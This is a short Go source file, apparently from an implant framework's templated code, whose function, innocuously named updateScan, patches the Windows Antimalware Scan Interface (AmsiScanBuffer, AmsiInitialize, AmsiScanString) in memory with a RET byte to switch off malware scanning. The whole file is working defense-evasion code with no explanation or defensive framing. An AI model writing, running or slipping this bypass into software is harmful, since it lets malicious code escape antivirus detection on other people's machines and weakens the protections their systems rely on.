package main
import ("log"; "unsafe"; "golang.org/x/sys/windows")
func updateScan() error {
	// load amsi.dll
	amsiDLL := windows.NewLazyDLL("amsi.dll")
	scanProc := amsiDLL.NewProc("AmsiScanBuffer")
	amsiInitialize := amsiDLL.NewProc("AmsiInitialize")
	amsiScanString := amsiDLL.NewProc("AmsiScanString")

	// patch
	pointeresses := []uintptr{
		scanProc.Addr(),
		amsiInitialize.Addr(),
		amsiScanString.Addr(),
	}
	patch := byte(0xc3)
	for _, pointer := range pointeresses {
		// skip if already patched
		if *(*byte)(unsafe.Pointer(pointer)) != patch {
			// {{if .Config.Debug}}
			log.Println("Patching AMSI")
			// {{end}}
			var oldProtect uint32
			err := windows.VirtualProtect(pointer, 1, windows.PAGE_READWRITE, &oldProtect)
			if err != nil {
				//{{if .Config.Debug}}
				log.Println("VirtualProtect failed:", err)
				//{{end}}
				return err
			}
			*(*byte)(unsafe.Pointer(pointer)) = 0xc3
			err = windows.VirtualProtect(pointer, 1, oldProtect, &oldProtect)
			if err != nil {
				//{{if .Config.Debug}}
				log.Println("VirtualProtect (restauring) failed:", err)
				//{{end}}
				return err
			}
		}
	}
	return nil
}

